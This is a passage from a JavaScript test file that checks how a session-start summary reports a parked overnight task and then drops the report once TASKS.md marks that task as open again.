  const start = launch(root, { startAgo: 40 * 3600, stopIn: -32 * 3600, bucket: ['- T-1', '- T-2'] });
  backdate(root, start, [{ t: start + 600, k: 'reg', id: 'T-1', cmd: 'status', exit: 0, text: '⏸ PARKED needs the logo', last: 'OK T-1' }]);
  assert.match(sessionStart(root), /The last night \(launched .*1 parked \(T-1\)[^\n]*\n[^\n]*\nPARKED T-1: needs the logo\n/);
  fs.writeFileSync(path.join(root, '.claude', 'TASKS.md'), fs.readFileSync(path.join(root, '.claude', 'TASKS.md'), 'utf8').replace('⏸ PARKED needs the logo', '⬜ OPEN the logo arrived'));
  assert.doesNotMatch(sessionStart(root), /The last night/);
  const none = project();
  assert.doesNotMatch(sessionStart(none), /The last night|A night is running/);
});
